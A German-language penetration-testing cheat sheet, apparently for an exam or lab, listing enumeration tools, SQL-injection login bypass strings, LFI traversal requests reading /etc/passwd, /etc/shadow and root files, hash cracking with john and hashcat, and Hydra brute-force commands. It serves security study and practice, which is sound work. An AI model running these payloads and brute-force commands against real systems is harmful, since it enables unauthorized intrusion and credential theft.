# CRACKING & ENUMERATION – Werkzeugkasten (OS-übergreifend)

> Gilt für **beide** Maschinen. Windows-/Linux-spezifisches → Teil 1 / Teil 2.
> **Merksatz – Dienst = eigener Client:** MySQL→`mysql`, SMB→`smbclient`, WinRM→`evil-winrm`,
> HTTP→Browser/`curl`. **`nc` NUR für rohe Ports / Reverse Shells** – nie zum Login in einen Dienst.

---

## 1. Wordlists (Setup zuerst!)
```bash
sudo gunzip /usr/share/wordlists/rockyou.txt.gz     # rockyou MUSS entpackt werden!
# Passwörter:  /usr/share/wordlists/rockyou.txt
# Web klein:   /usr/share/wordlists/dirb/common.txt
# Web groß:    /usr/share/wordlists/dirb/big.txt
# Web XL:      /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
```

---

## 2. Path- / Endpoint-Enumeration

> **Regel: Ordner-/Dateinamen NIE raten – enumerieren.** Ein Hinweis in der Lore ("uploads folder")
> heißt gobuster, nicht `/upload` → `/uploads` → `/uploadz` durchprobieren.

```bash
whatweb http://<IP>                                  # Tech-Stack / CMS / Version

# gobuster – Verzeichnisse & Dateien
gobuster dir -u http://<IP> -w /usr/share/wordlists/dirb/common.txt
gobuster dir -u http://<IP> -w /usr/share/wordlists/dirb/big.txt -x php,txt,html,aspx,zip,bak
# gobuster – vhosts / Subdomains
gobuster vhost -u http://<IP> -w subdomains.txt

# ffuf – flexibler (FUZZ = Platzhalter)
ffuf -u http://<IP>/FUZZ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
ffuf -u http://<IP>/FUZZ -w big.txt -e .php,.txt,.html,.bak,.zip
# ffuf – Parameter/Login fuzzen
ffuf -u http://<IP>/page?FUZZ=1 -w params.txt

# WordPress
wpscan --url http://<IP>/ --enumerate vp,vt,u
wpscan --url http://<IP> -U <user> -P rockyou.txt
```
**Immer prüfen:** `robots.txt` · offenes Directory-Listing (`Index of /`) · Quelltext-Kommentare.

---

## 2b. Web-App-Angriffe (Login / Datei-Lesen) – Prüfungspunkt!

### Authentication Bypass (Login-Formular)
```
1. Default Creds: admin/admin · admin/password · admin/<appname>
2. SQL-Injection im User- ODER Passwortfeld:
     ' OR '1'='1'-- -
     admin'-- -
     ' OR 1=1#
3. Response/Quelltext lesen: kommt der Hinweis "wrong password" (User existiert!)?
```

### LFI / Path Traversal ("root-Dateien lesen ohne root")
> Prüfungshinweis: *nicht komplett root, aber Exploit liest root-Dateien.* → LFI ist der Klassiker.
```bash
# Parameter ?file= / ?page= / ?path= testen:
curl "http://<IP>/index.php?file=../../../../etc/passwd"
curl "http://<IP>/index.php?file=../../../../etc/shadow"
curl "http://<IP>/page=../../../../root/root.txt"
# PHP-Wrapper (Quellcode statt Ausführung lesen):
curl "http://<IP>/?file=php://filter/convert.base64-encode/resource=config.php"   # -> base64 -d
# Windows-Ziel:
curl "http://<IP>/?file=..\..\..\..\windows\system32\drivers\etc\hosts"
```
> `/` am Ende / Anzahl der `../` durchprobieren (Prüfungsnotiz). Ergebnis base64? → CyberChef/`base64 -d`.

### POST-Body / Cookie manipulieren (File-Injection, Exploit mit curl nachbauen)
```bash
curl -X POST -d "<query/payload>" -b "<cookie>" http://<IP>/<endpoint>
curl -X POST -d "user=admin&pass=' OR '1'='1" http://<IP>/login
```

---

## 3. Hash identifizieren
```bash
hashid '<hash>'          # oder: hash-identifier
# Faustregeln:
#   $1$..  = MD5crypt    $6$..  = SHA512crypt
#   $2y$.. = bcrypt (LANGSAM – oft nicht knackbar, andere Wege suchen!)
#   32 hex = MD5 / NTLM  ->  Kontext entscheidet
```

---

## 4. Alles nach John bringen – `*2john`
```bash
zip2john  archive.zip   > hash.txt      # passwortgeschütztes ZIP
keepass2john db.kdbx    > hash.txt      # KeePass-Datenbank
ssh2john  id_rsa        > hash.txt      # SSH-Key-Passphrase
rar2john  archive.rar   > hash.txt
office2john dok.docx    > hash.txt
pdf2john  datei.pdf     > hash.txt
# allgemein: <format>2john   bzw.   x2john
```

---

## 5. John the Ripper
```bash
john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
john --show hash.txt                                  # geknackte anzeigen
# Format erzwingen:
john --format=raw-md5   --wordlist=rockyou.txt hash.txt
john --format=nt        --wordlist=rockyou.txt hash.txt   # NTLM
john --format=netntlmv2 --wordlist=rockyou.txt hash.txt   # Responder-Hash
john --format=sha512crypt --wordlist=rockyou.txt hash.txt # /etc/shadow ($6$)
```

## 6. Hashcat (schneller, GPU)
```bash
hashcat -m 0     hash.txt rockyou.txt      # MD5
hashcat -m 1000  hash.txt rockyou.txt      # NTLM
hashcat -m 5600  hash.txt rockyou.txt      # NetNTLMv2
hashcat -m 1800  hash.txt rockyou.txt      # sha512crypt ($6$)
hashcat -m 3200  hash.txt rockyou.txt      # bcrypt ($2y$) – langsam!
hashcat --show hash.txt
```

## 7. /etc/shadow knacken (wenn lesbar)
```bash
unshadow /etc/passwd /etc/shadow > combined.txt
john --wordlist=rockyou.txt combined.txt
```

---

## 8. Online-Cracker (wenn lokal zu langsam)
- `onlinehashcrack.com`
- `hashkiller.io/listmanager`
- `crackstation.net` (schnelle Lookups für ungesalzene Hashes)

---

## 9. Login-Bruteforce (Hydra)
```bash
hydra -l <user>       -P rockyou.txt ssh://<IP>
hydra -l <user>       -P rockyou.txt ftp://<IP>
hydra -P rockyou.txt  vnc://<IP>
# HTTP-POST-Formular (F=Fail-String aus der Antwort):
hydra -l admin -P rockyou.txt <IP> http-post-form "/login:user=^USER^&pass=^PASS^:Invalid"
```
> Bruteforce nebenher laufen lassen, nicht drauf warten. Erst Default-Creds & Loot.

---

## 10. Passwörter in Dateien finden
```bash
# Linux
grep -rin -E "pass|pwd|cred|api|secret" /var/www /opt /home 2>/dev/null
# Windows CMD / PowerShell
findstr /si password *.xml *.ini *.txt *.config
Get-ChildItem -Recurse -Filter *.txt | Select-String "password"
```

---

## 11. Encoding / Decoding (CyberChef für Ketten!)
```bash
# Base64
echo -n 'Text' | base64          # kodieren (-n = kein Newline)
echo '<b64>'   | base64 -d        # dekodieren
# URL-Encoding, Hex, ROT13, verschachtelt -> CyberChef (Browser in der VM)
```
**Prüfungs-Klassiker:** URL-Encoding für Auth-Bypass · Base64-verschachtelte Tokens · Hash → CyberChef "Magic".

---

## 12. Schneller Entscheidungsbaum "ich hab was gefunden"
```
Datei gefunden        -> file <x> ; strings <x> | less
  .zip passwortgesch.  -> zip2john -> john
  .kdbx (KeePass)      -> keepass2john -> john -> keepassxc öffnen
  id_rsa               -> ssh -i (chmod 600) ; ggf. ssh2john -> john
  Hash                 -> hashid -> john/hashcat (richtiges Format!)
  Klartext-Passwort    -> gegen SSH/SMB/WinRM/DB testen (Password-Reuse!)
  bcrypt ($2y$)        -> selten knackbar -> anderen Weg suchen
```
